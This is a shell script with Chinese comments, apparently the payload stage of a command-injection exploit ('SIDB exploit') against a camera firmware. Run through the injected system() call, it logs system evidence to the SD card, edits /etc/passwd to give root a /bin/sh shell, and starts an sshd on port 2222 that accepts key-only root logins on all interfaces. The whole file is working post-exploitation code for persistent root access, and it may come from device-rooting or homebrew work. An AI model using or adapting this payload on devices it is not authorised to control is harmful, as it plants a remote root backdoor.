#!/bin/sh
# M5 SD payload — 由 SIDB exploit 的 system("A:/;...;/log/sd/m5boot.sh") 调用。
# 布局沿用 a7c2 约定：p2(ext2) 挂载在 /log/sd，脚本/密钥在 /log/sd/m5/。
# 只做三件事：写标记日志、确保 root shell、启动 sshd(2222, 仅密钥)。
# 不改固件、不动相机网络配置；失败不致命（exploit 已执行完，进程状态无所谓）。

SD=/log/sd
RUN=/dev/m5run
LOG=$SD/m5/m5boot.log
PASSWD=/etc/passwd
SSHDIR=$SD/m5/ssh

log() { echo "m5boot: $*" >> "$LOG"; }

mkdir -p "$SD/m5" 2>/dev/null
log "=== invoked $(date) ==="
log "uid=$(id -u) cmdline=$(cat /proc/self/cmdline 2>/dev/null | tr '\0' ' ')"

# --- 1. 标记：命令执行成功的证据（写到 SD，便于离线确认）---
{
  echo "=== m5 sidb exploit: command execution confirmed ==="
  date
  id
  uname -a
  cat /proc/version
  echo "--- /proc/mounts ---"
  cat /proc/mounts
  echo "--- ps ---"
  ps
  echo "--- libmpr maps ---"
  grep -i libmpr /proc/*/maps 2>/dev/null | head -20
} > "$SD/m5/evidence.txt" 2>&1

# --- 2. root shell（/etc 在 nflasha10 vfat rw，可直接改）---
if grep -q '^root:.*:/bin/sh$' "$PASSWD" 2>/dev/null; then
    log "root shell already /bin/sh"
else
    cp "$PASSWD" "$SD/m5/passwd.before" 2>/dev/null
    sed 's|^\(root:.*\):[^:]*$|\1:/bin/sh|' "$PASSWD" > /etc/passwd.new && \
        mv -f /etc/passwd.new "$PASSWD" && \
        log "root shell set to /bin/sh" || log "passwd edit failed"
fi

# --- 3. sshd（沿用 a7c2 方式：端口 2222，仅密钥）---
mkdir -p "$RUN" /var/empty 2>/dev/null
chmod 700 "$RUN" 2>/dev/null; chmod 755 /var/empty 2>/dev/null
AUTH=$SSHDIR/authorized_keys
HOSTKEY=$SSHDIR/ssh_host_ecdsa_key
if [ ! -s "$AUTH" ]; then
    log "no authorized_keys; sshd skipped"
else
    [ -f "$HOSTKEY" ] || /usr/bin/ssh-keygen -t ecdsa -b 256 -N "" -f "$HOSTKEY" >/dev/null 2>&1
    chmod 600 "$HOSTKEY" 2>/dev/null
    cat > "$RUN/sshd_config" <<EOF
Port 2222
AddressFamily inet
ListenAddress 0.0.0.0
HostKey $HOSTKEY
PermitRootLogin prohibit-password
AllowUsers root
PubkeyAuthentication yes
PasswordAuthentication no
AuthorizedKeysFile $AUTH
UsePAM no
PidFile $RUN/sshd.pid
StrictModes no
MaxSessions 4
SetEnv PATH=/sbin:/bin:/usr/sbin:/usr/bin
EOF
    /usr/sbin/sshd -t -f "$RUN/sshd_config" 2>>"$LOG" && \
        /usr/sbin/sshd -f "$RUN/sshd_config" 2>>"$LOG" && \
        log "sshd started (port 2222, root key-only)" || log "sshd failed"
fi

log "=== done ==="
exit 0
